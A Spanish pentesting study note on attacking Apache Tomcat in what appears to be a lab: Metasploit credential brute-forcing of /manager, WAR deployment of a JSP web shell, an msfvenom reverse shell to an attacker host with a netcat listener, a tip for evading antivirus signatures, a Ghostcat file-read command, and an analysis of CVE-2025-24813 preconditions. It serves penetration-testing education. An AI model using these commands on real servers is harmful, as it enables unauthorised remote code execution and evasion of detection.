---
tags:
  - Web/Red-Team
  - Tomcat
  - Pentesting/Explotacion
Descripción: "El camino clásico: acceder al /manager con credenciales débiles → subir un .war con web shell → RCE. Y si el AJP está expuesto, Ghostcat como alternativa"
Fecha de actualización: 2026-12-14
Nota previa: "[[00 - Descubrimiento y enumeración de Tomcat]]"
Nota siguiente: "[[02 - Detección y evasión en Tomcat]]"
Area: "[[Common Applications.base|Common Applications]]"
---

El camino clásico: <mark style="background: #FFB86CA6;">acceder al `/manager` con credenciales débiles → subir un `.war` con web shell → RCE</mark>. Y si el AJP está expuesto, Ghostcat como alternativa.

# Brute force del Tomcat Manager

Tomcat usa **HTTP Basic auth** (credenciales en base64). Se fuerza el `/manager/html` con la wordlist de defaults:

```shell-session
msf6 > use auxiliary/scanner/http/tomcat_mgr_login
msf6 > set VHOST web01.inlanefreight.local
msf6 > set RPORT 8180 ; set RHOSTS 10.129.201.58 ; set STOP_ON_SUCCESS true
msf6 > run
[+] Login Successful: tomcat:admin
```

Alternativas: **Burp Intruder**, o un script propio (`mgr_brute.py -U http://host:8180/ -P /manager -u users.txt -p pass.txt`). Los wordlists de Metasploit (`tomcat_mgr_default_userpass.txt`) cubren los defaults típicos.

# WAR upload → RCE

El rol `manager-gui` permite desplegar aplicaciones subiendo un **`.war`**. Se empaqueta un JSP web shell y se despliega:

```shell-session
$ wget https://raw.githubusercontent.com/tennc/webshell/master/fuzzdb-webshell/jsp/cmd.jsp
$ zip -r backup.war cmd.jsp        # deploy en /manager/html → /backup/cmd.jsp
$ curl http://web01.inlanefreight.local:8180/backup/cmd.jsp?cmd=id
uid=1001(tomcat) gid=1001(tomcat)
```

O un reverse shell con `msfvenom` (Tomcat extrae y despliega el `.war` solo):

```shell-session
$ msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.15 LPORT=4443 -f war > backup.war
# deploy + nc -lnvp 4443
```

El módulo `multi/http/tomcat_mgr_upload` automatiza todo. **Limpiar** siempre con *Undeploy* (anotando ruta y hash para el informe).

> [!warning]+ Evasión de AV en el web shell
> Detalle útil: el `cmd.jsp` estándar lo marcan 2/58 motores. <mark style="background: #8000E1A6;">Un cambio trivial (cambiar `"Uploaded:"` por `"uPlOaDeD:"`) baja la detección a 0/58</mark> — recordatorio de lo frágiles que son las firmas por strings. Usar nombre aleatorio (MD5), limitar por IP de origen y password-protegerlo.

# Ghostcat (CVE-2020-1938)

<mark style="background: #FF5582A6;">LFI **no autenticada** por el conector **AJP** (puerto 8009)</mark>, en Tomcat < 9.0.31 / 8.5.51 / 7.0.100. Un `8009/tcp open ajp13` en el escaneo es la señal:

```shell-session
$ python2.7 tomcat-ajp.lfi.py app-dev.inlanefreight.local -p 8009 -f WEB-INF/web.xml
```

Solo lee ficheros **dentro del webapp** (no `/etc/passwd`), pero el [[00 - Descubrimiento y enumeración de Tomcat|`WEB-INF/web.xml`]] y otros ficheros sensibles bastan; y si además se puede subir un fichero, escala a RCE.

# CVE-2025-24813: el caso de calibración

Es la vulnerabilidad de Tomcat con más cobertura de los últimos años —CISA la añadió a su catálogo KEV, y hubo intentos de explotación a las pocas horas de la publicación— y es también un buen ejercicio de lectura crítica de un advisory.

**Versiones afectadas** según Apache: 11.0.0-M1 a 11.0.2, 10.1.0-M1 a 10.1.34 y 9.0.0.M1 a 9.0.98. Corregido en 11.0.3, 10.1.35 y 9.0.99. La rama 8.5.x está fuera de soporte y el aviso oficial no la lista, aunque análisis de terceros la consideran afectada: para 8.5.x la recomendación es migrar de rama, no parchear.

**El mecanismo**: una equivalencia de rutas en el procesamiento de `PUT` parciales permite crear un fichero con un nombre que empieza por punto (`PUT /x/session` crea `.x.session`), y Tomcat después **deserializa** ese fichero al acceder a la sesión. Es decir, no es un *upload* a RCE directo: es escritura controlada más deserialización.

> [!important]+
> <mark style="background: #FF5582A6;">Aquí está el matiz que casi ninguna nota de prensa recogió</mark>: Apache enumera **cuatro condiciones que deben darse a la vez**, y tres están desactivadas por defecto.
>
> 1. Escritura habilitada en el `DefaultServlet` (`readonly=false`) — **desactivado por defecto**.
> 2. Soporte de `PUT` parcial — activado por defecto.
> 3. La aplicación usa **persistencia de sesión en fichero** y en la ubicación por defecto — **desactivado por defecto**.
> 4. La aplicación incluye una librería utilizable como *gadget* de deserialización.
>
> <mark style="background: #8000E1A6;">Una instalación con configuración por defecto no es explotable por esta vía</mark>. En un pentest, antes de intentarlo conviene comprobar la condición 1 (un `OPTIONS` que devuelva `PUT` en `Allow`, o un `PUT` de prueba a una ruta inocua), porque sin ella no hay nada que hacer. Reportar "CVE-2025-24813, crítico" por coincidencia de versión y sin comprobar las condiciones es un falso positivo con nombre propio, y es exactamente lo que distingue un informe de escáner de uno de pentester.

La lección general, aplicable a cualquier advisory: <mark style="background: #FFB8EBA6;">la coincidencia de versión es una hipótesis, no un hallazgo</mark>. Lo que se reporta es la condición verificada.

> [!info]+ Modernización
> El vector default-creds → WAR sigue siendo el #1 en 2026. Ghostcat aún aparece en instancias con AJP expuesto. Añadir a la lista <mark style="background: #FFB86CA6;">**CVE-2024-50379 / CVE-2024-56337**</mark> (RCE por *race condition* de `PUT` parcial en sistemas de ficheros case-insensitive con el DefaultServlet en escritura). Herramientas: `nuclei -tags tomcat`, `ajpy`/nuclei para Ghostcat, `hydra`/msf para el brute del manager (ver [[00 - Introducción al brute forcing|Brute Forcing]]).

Qué rastro deja cada uno de estos vectores y cómo se evade, en [[02 - Detección y evasión en Tomcat]]; el conjunto de herramientas con el *cómo*, en [[03 - Arsenal de herramientas para Tomcat]].

> [!info]+ Fuentes
> - [Apache Tomcat — Security Advisories](https://tomcat.apache.org/security.html) para las versiones afectadas y corregidas de cada CVE.
> - CVE-2025-24813: condiciones de explotación según el aviso de Apache, recogidas en el [análisis de Rapid7](https://www.rapid7.com/blog/post/2025/03/19/etr-apache-tomcat-cve-2025-24813-what-you-need-to-know/) (que subraya que la persistencia en fichero está desactivada por defecto) y en el [de Recorded Future / Insikt Group](https://www.recordedfuture.com/blog/apache-tomcat-cve-2025-24813-vulnerability-analysis) (que extiende el rango a la rama 8.5.x fuera de soporte). Inclusión en el catálogo [KEV de CISA](https://www.cisa.gov/known-exploited-vulnerabilities-catalog).
> - [Apache Tomcat — AJP Connector](https://tomcat.apache.org/tomcat-9.0-doc/config/ajp.html) y [Manager App HOW-TO](https://tomcat.apache.org/tomcat-9.0-doc/manager-howto.html).
> - Consultado 2026-12-14.
